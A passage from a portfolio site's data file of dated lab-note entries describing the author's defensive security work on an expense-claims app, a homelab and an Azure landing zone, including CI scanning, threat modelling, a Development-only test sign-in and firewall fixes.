      'SecureExpenseClaims/SEC16.webp',
      'SecureExpenseClaims/SEC14.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-9-dev-sign-in',
    date: '2026-10-06',
    category: 'Secure Expense Claims',
    title: 'A sign-in that must never reach production',
    workedOn: [
      'Added a Development-only sign-in for testing roles locally',
      'Added a test proving it is ignored in Production',
    ],
    body: [
      "Until Entra ID arrives, I need to act as an employee, a manager or finance locally. I added a stub sign-in that trusts two request headers, one for a user ID and one for roles. It's also the most dangerous code in the project: if it ever ran in Azure, anyone could become an admin with one header. My threat model lists it as S2.",
      'The app only registers the stub in Development. Every other environment registers JWT bearer authentication with nothing configured yet, so it rejects every request with a 401 until Entra ID is set up. With no scheme at all, the authorization check would throw an exception and return a 500 instead.',
      'A test runs the app as Production and sends an admin header, and expects a 401. To make sure the test could catch the mistake, I changed the condition to true so the app registered the stub everywhere. That test failed and the other five passed. I also lost the Development-only OpenAPI endpoint while editing Program.cs, which no test covered, and only noticed by reading the diff.',
      'A shortcut for testing needs its own test proving it is off in production.',
    ],
    tools: ['ASP.NET Core', 'xUnit'],
    tags: ['Secure Expense Claims', 'authentication', 'testing'],
    screenshots: [
      'SecureExpenseClaims/SEC13.webp',
      'SecureExpenseClaims/SEC12.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-8-postgres-integration-tests',
    date: '2026-10-06',
    category: 'Secure Expense Claims',
    title: 'Testing against the real database',
    workedOn: [
      'Added integration tests that run against a throwaway Postgres 18 container',
      'Added a CI check that fails if the model changes without a migration',
    ],
    body: [
      "The database rules from the last step only counted if something tested them, so I added integration tests that run against real Postgres. Testcontainers starts a Postgres 18 container for the test run, the API points at it instead of my local database, and the test setup applies the real migrations before any test runs. An in-memory database would have been quicker, but it ignores check constraints and has no xmin column, so it can't test the two rules I most wanted to prove.",
      "One test inserts a claim with an amount of -5 and expects the database to refuse it. The other simulates two people loading the same claim: the first saves a change, and the second save has to fail with a concurrency error instead of overwriting it. Both pass on my Mac and in CI, where GitHub's runners have Docker.",
      'I also added dotnet ef migrations has-pending-model-changes to the API job. It compares the C# model with the last migration and fails if they differ, so a model change can\'t merge without its migration. Before relying on it, I added a property without a migration and ran it: exit code 1 and "Changes have been made to the model since the last migration". On the real model it exits 0.',
      'A test double that skips the rules you care about can only prove the code around them.',
    ],
    tools: [
      'Testcontainers',
      'xUnit',
      'EF Core',
      'PostgreSQL',
      'GitHub Actions',
    ],
    tags: ['Secure Expense Claims', 'testing', 'database', 'CI/CD pipeline'],
    screenshots: [
      'SecureExpenseClaims/SEC11.webp',
      'SecureExpenseClaims/SEC10.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-7-data-model',
    date: '2026-10-05',
    category: 'Secure Expense Claims',
    title: 'Putting the money rules in the database',
    workedOn: [
      'Designed the users, claims and audit tables and generated the first EF Core migration',
      'Tested the amount constraint and the concurrency column against Postgres',
    ],
    body: [
      "I added the first three tables: users with their manager and bank details, claims, and an append-only audit log. Roles aren't in the database, because they'll come from Entra ID. Amounts are numeric(12,2), because a floating-point type can't represent money exactly. Statuses are stored as text, so the audit log reads \"Approved\" rather than 2. IDs are version 7 GUIDs, which can't be guessed but still sort by creation time, so the indexes stay compact.",
      "Two rules live in the database itself rather than only in the API. A check constraint rejects any claim with an amount of zero or less, and when I inserted -5 by hand, Postgres refused it. Each claim also carries a version number from Postgres's xmin system column, so if a manager approves a claim while the employee is editing it, the second save fails instead of overwriting the first. The generated migration listed xmin as a column to create, which Postgres would reject. I applied it to see, and Npgsql skipped it as it should.",
      'Autocomplete turned uint into AvxVnniInt16, a CPU vector type, and added the using line for it. That compiled, so I only caught it by reading the diff.',
      'A rule the database enforces still holds when a bug or a hand-written query skips the application.',
    ],
    tools: ['EF Core', 'PostgreSQL', '.NET 10'],
    tags: ['Secure Expense Claims', 'database', 'data integrity'],
    screenshots: ['SecureExpenseClaims/SEC9.webp'],
  },
  {
    id: 'portfolio-site-entry-4-live-site-check',
    date: '2026-10-03',
    category: 'Portfolio Site',
    title: 'Checking the live site after every deploy',
    workedOn: [
      'Checked which security headers GitHub Pages actually sends, and found none',
      'Wrote a script that checks the HTTP to HTTPS redirect and the CSP meta tag on the live site',
      'Added it as a CI job that runs after each deploy',
    ],
    body: [
      "I planned to check the site's security headers after each deploy, so I looked at what GitHub Pages sends first. There was no HSTS, no X-Content-Type-Options and no frame-ancestors, and Pages doesn't let you set any of them. So the check covers what I do control: http:// has to return a 301 to https://, and the HTML has to contain the CSP meta tag my build adds. The script requests the page with the commit SHA in the query string so the CDN's 10-minute cache can't hand back the previous build.",
      'Before relying on it I made it fail. Against charlesgoodsir.com it printed two oks, and against example.com, which serves plain HTTP, it failed with a 200 where it expected a 301. It runs in CI after the deploy job, so it is skipped on PRs the same way the deploy is.',
      "While editing I pasted a line of the script into the end of ci.yml by mistake. actionlint caught it before I committed. GitHub would have rejected the workflow, and CI wouldn't have run at all.",
      "A check is only useful for what it can see. The headers Pages can't send are written down as a known gap rather than left out.",
    ],
    tools: ['GitHub Actions', 'curl', 'Bash', 'actionlint', 'ShellCheck'],
    tags: [
      'Portfolio Site',
      'CI/CD pipeline',
      'Content Security Policy',
      'HTTPS',
    ],
    screenshots: ['PortfolioSite/PS3.webp'],
  },
  {
    id: 'portfolio-site-entry-3-deploy-on-merge-audit-gate',
    date: '2026-10-03',
    category: 'Portfolio Site',
    title: 'Deploying on merge, and an audit gate that went red on its own',
    workedOn: [
      'Added a Prettier check to CI, and fixed the one tracked file it flagged',
      'Replaced the manual npm run deploy with a GitHub Pages deploy job that only runs on main, after every check passes',
      'Hit a new high-severity advisory in braces, pulled in only by gh-pages',
      'Removed gh-pages instead of running npm audit fix --force',
    ],
    body: [
      'Until now the site went live when I ran npm run deploy from my laptop. CI checked every PR, but nothing stopped me deploying a build that had never passed it. I added a deploy job to the same workflow. On a push to main the check job uploads the dist folder it already built, and the deploy job only runs once both the checks and the secret scan pass. Only that job gets permission to write to Pages, so the jobs that run PR code never can. The github-pages environment also only accepts deploys from main, so GitHub enforces the rule as well as my YAML. Before that I added a Prettier check to CI. It flagged a trailing comma in my tracked VS Code settings, so I fixed that in the same commit.',
      "The PR went red, but not because of anything I'd changed. npm audit failed on a new high-severity advisory in braces, a denial of service through deeply nested patterns. I traced it with npm ls: gh-pages, then globby, fast-glob and micromatch, then braces. The suggested fix was npm audit fix --force, which would have downgraded gh-pages to an older version, a breaking change to a tool this PR was replacing anyway.",
      'So I removed gh-pages and its deploy scripts, and the audit came back with 0 vulnerabilities. There is no manual deploy left. If the workflow breaks, I fix the workflow. I kept the old gh-pages branch, so I can point Pages back at it if the new deploy fails. After the merge, the run on main went green: checks, secret scan, then the deploy, and the new build was live. Then I removed gh-pages from the branches the github-pages environment accepts, so main is the only branch that can deploy.',
      'The quickest way to fix a vulnerable dependency can be to remove it. Check whether you still need it before forcing an upgrade.',
    ],
    tools: ['GitHub Actions', 'GitHub Pages', 'npm audit', 'Prettier'],
    tags: [
      'Portfolio Site',
      'CI/CD pipeline',
      'supply chain',
      'continuous deployment',
    ],
    screenshots: ['PortfolioSite/PS1.webp', 'PortfolioSite/PS2.webp'],
  },
  {
    id: 'secure-expense-claims-entry-6-postgres-health-checks',
    date: '2026-10-02',
    category: 'Secure Expense Claims',
    title: 'A health check that failed for the right reason',
    workedOn: [
      'Added Postgres 18 in Docker Compose and connected the API with EF Core',
      'Split health checks into liveness and readiness',
    ],
    body: [
      "Phase 1 started with the database. Postgres 18 runs in Docker Compose, the newest version Azure's Flexible Server supports, so local and Azure will match. The port is published on 127.0.0.1 only. A plain 5432:5432 would expose it to my whole network, and I found out on the homelab that Docker's published ports skip the host firewall. The password lives in a gitignored .env file, and Compose refuses to start without it. The API's connection string is in .NET user-secrets, outside the repo. In Azure there will be no password at all, because the app will sign in with a managed identity.",
      "I split the health endpoint in two. /health only says the process is running, and /health/ready also opens a database connection. In Azure, the platform restarts containers that fail liveness and stops sending traffic to ones that fail readiness, and a database outage shouldn't cause restarts. It also keeps CI simple, because the existing test only calls /health and never needs a database.",
      'The first readiness check returned 503 while the database was running and healthy. The Postgres log showed password authentication failing at the same second as my request. I had pasted the connection string command with the placeholder text still in it, so the user-secret said "<your .env password>". After fixing it, readiness returned 200, and stopping the database turned it back to 503 while liveness stayed at 200.',
      "An error I wasn't expecting still told me the check worked, because it failed on the exact thing it was there to check.",
    ],
    tools: [
      'PostgreSQL',
      'Docker Compose',
      'EF Core',
      'ASP.NET Core',
      '.NET user-secrets',
    ],
    tags: [
      'Secure Expense Claims',
      'database',
      'health checks',
      'secrets management',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC7.webp',
      'SecureExpenseClaims/SEC8.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-5-gitleaks-proof-phase-0',
    date: '2026-10-02',
    category: 'Secure Expense Claims',
    milestone: true,
    title: 'Trying to merge a fake secret',
    workedOn: [
      'Opened a PR with a fake API key to prove the secret scan blocks it',
      'Finished Phase 0: threat model, CI and required checks',
    ],
    body: [
      "The last test for Phase 0 was to try to merge a secret. I committed a config.txt with a made-up api_key value on a test branch. I picked a generic key rather than an AWS-shaped one, because gitleaks skips AWS keys ending in EXAMPLE, and GitHub's own push protection might have blocked an AWS key before CI saw it, which would have tested a different control. Before pushing, I ran gitleaks on the same commits locally, so I knew CI would see it.",
      "On the PR, the secret scan failed with one finding, rule generic-api-key in config.txt, with the value redacted in the log. The other five checks passed, and the ruleset blocked the merge. I closed the PR without merging and deleted the branch. The fake value is still in the closed PR's history, which is why it had to be something that was never real.",
      "That finishes Phase 0. There's a STRIDE threat model with 24 threats written before any code, and every PR to main has to pass six checks. Each check has been seen failing on something real or something I planted, so none of them is assumed to work.",
      "A check I haven't seen fail could be broken without my knowing.",
    ],
    tools: ['gitleaks', 'GitHub Actions', 'GitHub rulesets'],
    tags: [
      'Secure Expense Claims',
      'secret scanning',
      'branch protection',
      'CI/CD pipeline',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC5.webp',
      'SecureExpenseClaims/SEC6.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-4-actionlint',
    date: '2026-10-02',
    category: 'Secure Expense Claims',
    title: 'Linting the workflows themselves',
    workedOn: [
      'Added actionlint to CI and made it a required check',
      'Proved it catches a broken workflow before relying on it',
    ],
    body: [
      "Prettier formats my YAML on save, but it only checks that the file is valid YAML, not that it's a valid workflow. A job with a misspelled key is still valid YAML, so GitHub would only complain when it tried to run it. I added actionlint as a sixth CI job. It checks workflow keys, expressions and if: conditions, and runs shellcheck over every run: block. I install it the same way as Trivy: download the release and its checksum file and check the hash before using it.",
      'Before trusting it, I made a copy of ci.yml with runs-on changed to run-on in every job and ran actionlint on it. It reported 12 errors, two for each of the six jobs, and exited with 1. The real workflows came back clean. Once it had run on its own PR, I added Workflow lint to the required checks on main, so there are now six.',
      'Every file type needs its own check. A file can be well formatted and still be wrong for the tool that reads it.',
    ],
    tools: ['actionlint', 'shellcheck', 'GitHub Actions', 'GitHub rulesets'],
    tags: ['Secure Expense Claims', 'CI/CD pipeline', 'branch protection'],
  },
  {
    id: 'secure-expense-claims-entry-3-auto-merge-required-checks',
    date: '2026-10-02',
    category: 'Secure Expense Claims',
    title: "An auto-merge that didn't wait for CI",
    workedOn: [
      'Added Dependabot with auto-merge for minor and patch updates',
      'Made the CI checks required on main and sorted the major updates by hand',
    ],
    body: [
      'I added Dependabot for NuGet, npm and GitHub Actions, with a workflow that turns on auto-merge for minor and patch updates and leaves major ones for me. I knew that until the ruleset on main required status checks, "merge once checks pass" would mean merge straight away. The first Dependabot PR showed it. A patch update to the xunit runner merged one second after the secret scan finished, while the other four checks were still running. They all passed afterwards, so nothing bad got in, but a failing check wouldn\'t have stopped it.',
      "I added the five CI jobs to the ruleset as required checks, tied to the GitHub Actions app so a status with the same name from somewhere else doesn't count. Branches also have to be up to date with main before they merge. Later I committed a .gitignore change straight to my local main and tried to push it, and GitHub rejected it. I moved the commit to a branch and opened a PR.",
      "Five major updates were left for me. I merged the test SDK, coverlet and the xunit runner one at a time, letting Dependabot rebase the rest in between. TypeScript 7 passed CI because this project uses oxlint rather than typescript-eslint. I closed the @types/node 26 update, because the types should match Node 24, which is what the project runs, and added an ignore rule so it doesn't come back.",
      'An automation setting depends on the rules around it. Auto-merge was set up correctly and still merged before CI finished, because the ruleset gave it nothing to wait for.',
    ],
    tools: ['Dependabot', 'GitHub Actions', 'GitHub rulesets'],
    tags: [
      'Secure Expense Claims',
      'Dependabot',
      'branch protection',
      'supply chain',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC3.webp',
      'SecureExpenseClaims/SEC4.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-2-ci-first-findings',
    date: '2026-10-02',
    category: 'Secure Expense Claims',
    title: 'CI on every PR, and what it found on the first run',
    workedOn: [
      'Added CI: build and test, lint and npm audit, gitleaks, Semgrep and Trivy on both images',
      'Fixed two image findings and accepted a third with an expiry date',
    ],
    body: [
      "Every PR now runs five checks: the API build and tests, the frontend lint, build and npm audit, gitleaks, Semgrep, and Trivy on both container images. I install Trivy by downloading the binary and its checksum file and checking the hash before running it. I stopped using the trivy-action wrapper after finding that my homelab pins it to a commit that doesn't exist in the action's repository. The plan said to run dotnet list package --vulnerable, but that command exits 0 even when it finds something. NuGet already audits on every restore, so I made high and critical advisories into errors. When I added System.Text.Json 8.0.4 as a test, the restore failed with NU1903.",
      "The first run failed on three findings. Semgrep flagged the API Dockerfile for having no USER line. The chiseled .NET image already runs as user 1654, but Semgrep can't see what the base image sets, so I added USER $APP_UID to make it explicit. Trivy found a HIGH pcre2 CVE in the nginx image, which an apk upgrade in the Dockerfile fixed. It also found a HIGH OpenSSL CVE in the .NET image. Ubuntu has released the fix, but Microsoft hasn't rebuilt the chiseled image yet, and that image has no package manager to upgrade it with. I accepted that one with a written reason and an expiry date of 16 October, so the build goes red again if the image still hasn't been rebuilt.",
      'The mistakes along the way were mine and mostly about where files go. I put the workflow in github/ without the dot, then put dependabot.yml inside the workflows folder. Neither would have run, and nothing would have told me. I named the ignore file .yml while the workflow pointed at .yaml. I also left out the final newline three times, which is why I set up Prettier to format on save.',
      "A misplaced config file doesn't fail. It just never runs, so the only way to know a check works is to see it fail on something real.",
    ],
    codeSnippets: [
      {
        label: 'Directory.Build.props: NuGet audit fails the restore',
        code: `<NuGetAuditMode>all</NuGetAuditMode>
<NuGetAuditLevel>high</NuGetAuditLevel>
<WarningsAsErrors>$(WarningsAsErrors);NU1903;NU1904</WarningsAsErrors>`,
      },
      {
        label: '.trivyignore.yaml: an accepted finding that expires',
        code: `vulnerabilities:
  - id: CVE-2026-84782
    statement: >-
      OpenSSL in the aspnet:10.0-noble-chiseled base image. Ubuntu has the fix
      (3.0.13-0ubuntu3.16) but Microsoft hasn't rebuilt the image yet, and
      chiseled images have no package manager to upgrade it. Recheck when this
      expires; drop it once the rebuilt image scans clean.
    expired_at: 2026-10-16`,
      },
    ],
    tools: [
      'GitHub Actions',
      'Trivy',
      'Semgrep',
      'gitleaks',
      'NuGet audit',
      'Prettier',
    ],
    tags: [
      'Secure Expense Claims',
      'CI/CD pipeline',
      'container security',
      'supply chain',
    ],
    screenshots: [
      'SecureExpenseClaims/SEC1.webp',
      'SecureExpenseClaims/SEC2.webp',
    ],
  },
  {
    id: 'secure-expense-claims-entry-1-threat-model-scaffold',
    date: '2026-10-01',
    category: 'Secure Expense Claims',
    title: 'A threat model before any code',
    workedOn: [
      'Wrote a STRIDE threat model before any app code: 6 assets, 5 trust boundaries and 24 threats, each with a planned control and the phase it lands in',
      'Scaffolded a .NET 10 API and a React frontend, with Dockerfiles that run as non-root users',
    ],
    body: [
      "This project joins my two previous ones. The homelab was an app with a security pipeline, and the landing zone was locked-down Azure infrastructure. This one is an expense claims app on Azure: employees submit claims with receipts, managers approve them, and finance pays them. I picked it because money, approvals and file uploads give me real access-control rules to break later, which a CRUD demo wouldn't.",
      "Before any app code, I wrote a STRIDE threat model with 24 threats, each tied to a control and the phase that builds it. Two threats shape the design. A manager must not approve their own claim, which is a separation-of-duties rule I need to test on purpose. And a request for someone else's claim returns 404, so a 403 can't confirm the claim exists and IDs can't be enumerated.",
      "The plan wanted CI to build, test and scan the app in the first phase, but there was no app yet. The homelab got around this with a test job that only printed a message. This time I scaffolded the templates first: a .NET 10 API with a /health endpoint and one integration test, and a Vite React app. The API image is Microsoft's chiseled image with no shell, running as user 1654, and the frontend runs on unprivileged nginx. I built both on the mini PC, which is how I found Docker's published ports getting around its firewall.",
      'A pipeline that checks a placeholder proves nothing, so give it real code to fail on from the first run.',
    ],
    tools: [
      '.NET 10',
      'ASP.NET Core',
      'xUnit',
      'React',
      'Vite',
      'Docker',
      'STRIDE',
    ],
    tags: [
      'Secure Expense Claims',
      'threat modelling',
      'STRIDE',
      'Docker',
      'CI/CD pipeline',
    ],
  },
  {
    id: 'appsec-homelab-entry-22-docker-bypassed-ufw',
    date: '2026-10-01',
    category: 'AppSec Homelab',
    title: 'My firewall said deny, and Docker answered anyway',
    workedOn: [
      'Pointed a Docker context at the mini PC over SSH so I could build images there instead of on my Mac',
      "Found that containers published on ports ufw doesn't allow were still reachable from my Mac",
      'Added a DOCKER-USER rule so published container ports follow the same LAN-only limit as ufw, and tested it with a port that had answered before',
      'Removed the ufw rules that allowed SSH from anywhere, including over IPv6',
      'Corrected my risk assessment, which said password login was disabled',
    ],
    body: [
      "I needed to build the Docker images for my new project, and Docker Desktop wasn't running on my Mac, so I pointed a Docker context at the mini PC over SSH. Getting there took a few tries. The mini PC had moved from 192.168.x.13 to .18, so my SSH config pointed at nothing. I ran the first docker --context command inside an SSH session on the mini PC, where the name homelab means nothing. And Docker's SSH connection can't answer a passphrase prompt, so it failed until I loaded my key into the macOS agent with the passphrase in Keychain.",
      "Once it worked, I ran the test containers on 8081 and 8082, because the homelab app already has 8080. Both answered from my Mac. ufw was active with default deny, and the only app port it allowed was 8080. Docker publishes ports with DNAT, so that traffic goes through the FORWARD chain and never hits ufw's INPUT rules. Over IPv6 it was different: 8080 timed out from my Mac, because Docker hands IPv6 to a proxy on the host and ufw filters that.",
      "The fix is a block in /etc/ufw/after.rules for the DOCKER-USER chain, which Docker checks before its own rules. It allows replies to connections the containers opened, allows 192.168.x.0/24 to reach original port 8080, and drops anything else new coming in on the Wi-Fi interface. NAT has already rewritten the port to the container's by then, so the rule matches on conntrack's original destination port. After a reload, 8080 still returned 200 from my Mac, and containers could still reach the internet. The first run of the 8081 test was invalid because the test container mapped the wrong port, so I reran it and also curled it from the mini PC itself: 200 locally and a timeout from my Mac, so the firewall was what blocked it.",
      "I also removed the ufw rules that allowed SSH from anywhere. The mini PC has public IPv6 addresses, and I haven't checked yet whether my router blocks inbound IPv6. SSH now only answers over IPv4 from the LAN. I kept password login on as a fallback in case I lose the key, which meant my risk assessment was wrong: it said key-only auth with passwords disabled. I corrected it and added the Docker bypass and the IPv6 check as gaps.",
      "ufw status showed exactly what I expected, and it still didn't describe what was reachable. I only found out because a port I never opened answered.",
    ],
    tools: ['ufw', 'iptables', 'Docker', 'SSH'],
    tags: [
      'AppSec Homelab',
      'firewall',
      'Docker',
      'network security',
      'risk assessment',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-22-wrap-up',
    date: '2026-10-01',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title:
      "Finishing the landing zone: what it caught, and what it still isn't",
    workedOn: [
      'Finished the landing zone: a gated Terraform pipeline, private endpoints, audit logging and a weekly drift check',
      'Went back over which controls caught real mistakes rather than the tests I set up for them',
      'Wrote down the limits: checksums from the same source as their downloads, a lock file that trusts its first download, and unpinned Trivy rules',
      'Listed what production would need: a second reviewer, a self-hosted agent in the VNet, nightly drift alerts, variables, and signature verification',
    ],
    body: [
      'The landing zone is finished. It is a small Azure environment in Terraform that can only be deployed through the pipeline: validate, a Trivy scan, plan, a manual approval, then apply of the exact plan I approved. The storage account and Key Vault are closed to the internet and reachable through private endpoints in the VNet, their access logs go to Log Analytics, and a weekly check fails if Azure drifts from the code. The pipeline signs in with OIDC, so no secret is stored anywhere.',
      "Looking back, the controls caught real mistakes, not only the ones I set up to test them. The scanner blocked six misconfigurations in code I had written. The branch ruleset rejected a commit I pushed at main by accident, because I had made the branch from origin/main. And reading a plan before approving it turned up two changes I hadn't made, which turned out to be a diff that came back on every plan.",
      "It isn't production-ready, and I can say where. Each checksum comes from the same place as its download, so it catches a corrupted file but not someone who controls the release. Signature verification would close that, with cosign for Trivy and GPG for HashiCorp. The provider lock file trusts its first download. Trivy's rules update on every run, which is how new findings appeared without any code change. With a team I would also want a second reviewer on PRs, a self-hosted agent inside the VNet for any data-plane work, nightly drift checks that alert someone, and variables so the same code can build dev and prod.",
      'What I would do differently: read every -/+ in a plan before approving, because the storage account replace showed its delete-then-create in advance. Read the full log rather than the last error, because the real auth failure was further up. And branch from an up-to-date local main instead of origin/main.',
      "Every control I trust here is one I triggered on purpose: a PR to prove Apply skips, a portal tag to prove drift detection goes red, a push to main to prove the ruleset holds. A control I haven't seen fail is one I am only assuming works.",
    ],
    tools: [
      'Terraform',
      'Azure DevOps',
      'Trivy',
      'Log Analytics',
      'Private Link',
      'YAML',
    ],
    tags: [
      'Secure Azure Landing Zone',
      'retrospective',
      'Terraform',
      'CI/CD pipeline',
      'supply chain',
      'drift detection',
    ],
  },
  {
    id: 'portfolio-site-entry-2-rulesets-signing-dependabot',
    date: '2026-10-01',
    category: 'Portfolio Site',
    title:
      'A required-checks rule with nothing in it, and signing my own commits',
    workedOn: [
      'Found two layers protecting main, a ruleset and classic branch protection, and that the ruleset required status checks but listed none',
      'Removed an always-on bypass that let Dependabot push straight to main',
      'Replaced both layers with one ruleset: PRs with passing CI and the secret scan, signed commits, and an admin bypass that only works through a PR',
      'Set up SSH commit signing with my GitHub key, and confirmed GitHub marks the commits Verified',
      'Split Dependabot so major updates get their own PRs, and auto-merge only explicit minor and patch updates once checks pass',
    ],
    body: [
      "I checked the rules on main after adding CI, expecting them to enforce it. They didn't. There were two layers: a ruleset, and older classic branch protection on top of it. The ruleset had required status checks switched on with an empty list, so a PR with failing tests could still merge. The classic rule wanted one approval, which I can't give my own PR, and had the branch locked, so every merge so far had gone through the admin bypass. That bypass skips CI too. The ruleset also gave Dependabot an always-on bypass, which would have let it push to main with no PR at all.",
      'I replaced both with one ruleset. A change to main now needs a PR, the "Lint, test, build, audit" and "Secret scan" checks passing, and signed commits. The checks are tied to GitHub Actions\' app ID, so a check with the same name from another app doesn\'t count. My admin bypass only works through a PR, and Dependabot has no bypass. I found out it worked when I tried to push straight to main and GitHub refused it.',
      "Signed commits were already required by the old rule, but my own commits weren't signed. Merges only passed because GitHub signs the merge commits it creates. I set git to sign with my existing GitHub SSH key, uploaded it as a signing key, and GitHub now shows my commits as Verified.",
      "Dependabot's first run put all 16 npm updates in one PR, including 7 major versions. TypeScript 7 is outside typescript-eslint's supported range, so npm ci failed and blocked everything else in the group. Majors now get their own PRs. A workflow turns on auto-merge for Dependabot PRs whose update type is explicitly minor or patch, so an empty or unknown type stays manual. It runs on pull_request rather than pull_request_target, so a PR's code never runs with write access. Then I sorted the majors by hand: react-router 8 merged after I checked its breaking changes, Vite 8 and plugin-react 6 went in together because one needs the other, and TypeScript 7 is ignored until typescript-eslint supports it.",
      'A rule that is switched on but empty looks the same as one that works. The only way I found out was by reading what it checked.',
    ],
    tools: [
      'GitHub rulesets',
      'GitHub Actions',
      'Dependabot',
      'SSH commit signing',
    ],
    tags: [
      'Portfolio Site',
      'branch protection',
      'signed commits',
      'Dependabot',
      'supply chain',
      'CI/CD pipeline',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-21-terraform-sign-in-template',
    date: '2026-10-01',
    category: 'Secure Azure Landing Zone',
    title: 'One sign-in block, and knowing which test covers what',
    workedOn: [
      'Moved the sign-in and terraform init block, copied into Plan, Apply and the weekly drift check, into one template: templates/terraform-azure.yml',
      'Made the template own the whole task (sign in, init, then the command the caller passes in), because environment variables end with each step and the OIDC token only exists inside the task that requested it',
      'Cut 74 lines down to 12, plus the template',
      'Caught parameters misspelled as paremters in three places before committing',
      'Tested each pipeline the way it could be tested: the PR run for Plan, a manual run for the drift check, and the merge itself for Apply',
    ],
    body: [
      "The sign-in and terraform init block had been copied into Plan, Apply and the weekly drift check. I moved it into one template, templates/terraform-azure.yml. It can't be a template that only signs in, because environment variables end with each step, and the OIDC token only exists inside the task that requested it. So the template owns the whole task (sign in, init, then run whatever command the caller passes in), and each pipeline passes its own: plan, apply, or the drift check's exit-code handling. 74 lines became 12, plus the template.",
      "Before committing, I'd spelled parameters as paremters in three places. All three would have failed the pipeline loudly, but fixing them first was cheaper.",
      "The testing was the interesting part, because no single run covered all of it. The PR run tested the template through Plan, which showed No changes. It didn't touch the drift pipeline's file, so I ran that by hand against my branch, and it was green. And because PR runs skip Apply, Apply's use of the template was only tested by the merge itself. After approval it finished 0 added, 0 changed, 0 destroyed.",
      'A green check only covers what it actually ran. Know which parts each test skips, and test those another way.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ28.webp',
      'SecureAzureLandingZone/SALZ29.webp',
      'SecureAzureLandingZone/SALZ30.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'pipeline templates',
      'OIDC',
      'CI/CD pipeline',
      'Azure DevOps',
    ],
  },
  {
    id: 'portfolio-site-entry-1-redesign-tests-and-ci',
    date: '2026-10-01',
    category: 'Portfolio Site',
    title:
      'Rebuilding the site, correcting my own copy, and adding tests and CI',
    workedOn: [
      'Turned Lab Notes from 52 full entries on one page into a shelf of project notebooks, with a short list of entries inside each',
      'Renamed CyberDiary to Lab Notes and kept the /diary URLs, so links I had already shared still work',
      'Gave the OWASP page a status grid and a page per risk, and split each risk into what I have done and what is next',
      "Added seven tests on Node 24's built-in runner and a GitHub Actions workflow with a gitleaks scan",
    ],
    body: [
      'The Lab Notes page rendered all 52 entries in full, one after another. A recruiter landing on it saw a wall of text with a row of filters. It is now a shelf with one notebook per project, a short list of entries inside each, and a Start here box with the latest milestone from each project. I renamed it from CyberDiary to Lab Notes and kept the /diary URLs, so links I have already shared still work.',
      'The OWASP page got the same treatment: a grid of the ten risks with their status, and a page for each one. I split every risk into what I have done and what is next, and cut 16 tools from the lists because nothing in these notes shows me using them.',
      'The About page had a bigger problem than its length and needed some cleaning up.  At Datacom I build local council environments with .NET tooling, export their configuration as JSON, and watch the pipeline that builds the cloud environment from it. The pipelines with security gates are in my own projects. I rewrote the About page, the Home page and my CV to say that.',
      "Then I added tests and CI. The tests run on Node 24's built-in runner, so they need no new packages. They check what TypeScript can't see: entry IDs are unique, entries stay newest first, every screenshot and script path resolves, every OWASP link points at a real entry, and every nav page has a route and a flag in the CTF map. To prove they work, I added a nav page with no flag and moved an entry out of date order, and both tests failed. A GitHub Actions workflow now runs lint, the tests, a Linux build and npm audit on every PR, plus a gitleaks scan, with each Action pinned to a commit SHA and Dependabot keeping the pins current. It has not run yet; the first push will tell me whether it works.",
      'Most of today was just cutting down long reads, tweaking designs and making sure it was user friendly.',
    ],
    tools: [
      'React',
      'TypeScript',
      'Node.js test runner',
      'GitHub Actions',
      'gitleaks',
      'Dependabot',
    ],
    tags: [
      'Portfolio Site',
      'redesign',
      'testing',
      'CI/CD pipeline',
      'GitHub Actions',
      'secret scanning',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-20-drift-detection-pipeline',
    date: '2026-09-30',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title: 'A weekly drift check, and a config that would have passed review',
    workedOn: [
      'Added a second pipeline that only plans: terraform plan -detailed-exitcode, which exits 0 when Azure matches the code, 1 on an error, and 2 on drift, so any non-zero exit fails the run',
      'Set trigger: none and pr: none so it never runs Apply or waits at the approval gate, and always: true so ADO still runs it when there are no new commits, since drift happens in Azure, not in git',
      'Caught two typos in the schedule: a cron with four fields instead of five, and includes instead of include, neither of which would have failed the PR, since the PR runs the main pipeline, not this file',
      'Confirmed cron runs in UTC, so "Monday 3am" in Brisbane is Sunday, day 0',
      'Proved it works by tagging the resource group drifttest in the Portal: the pipeline went red with "Drift detected" and a plan to remove the tag, then green again once the tag was deleted',
      "Checked the service connection's permissions after registering the new pipeline and confirmed only the two pipelines are listed",
    ],
    body: [
      'I added a second pipeline that only plans. It runs terraform plan -detailed-exitcode, which exits 0 when Azure matches the code, 1 on an error and 2 when something has drifted. Any non-zero exit fails the run, so drift shows up as red. It lives in its own file with trigger: none and pr: none, so it never runs Apply and never waits at the approval gate. always: true matters because ADO skips a scheduled run when there are no new commits, and drift happens in Azure, not in git.',
      'My first version had two typos in the schedule: a cron with four fields instead of five, and includes instead of include. Neither would have failed the PR, because the PR runs the main pipeline, not this file. ADO does not read it until you register it. The schedule was also easy to get wrong: cron runs in UTC, so "Monday 3am" in Brisbane is Sunday, day 0.',
      'To prove it works, I added a drifttest tag to the resource group in the Portal and ran the pipeline. It went red with "Drift detected", and the plan wanted to remove the tag. I deleted the tag, ran it again, and it went green. Registering the pipeline did not ask me to permit the service connection, because ADO authorises a pipeline\'s resources when the owner creates it. I checked the connection\'s permissions and they list only the two pipelines.',
      'A config file is not tested until something reads it. If the PR checks do not run it, they have not reviewed it.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ26.webp',
      'SecureAzureLandingZone/SALZ27.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'drift detection',
      'CI/CD pipeline',
      'Azure DevOps',
    ],
  },
  {
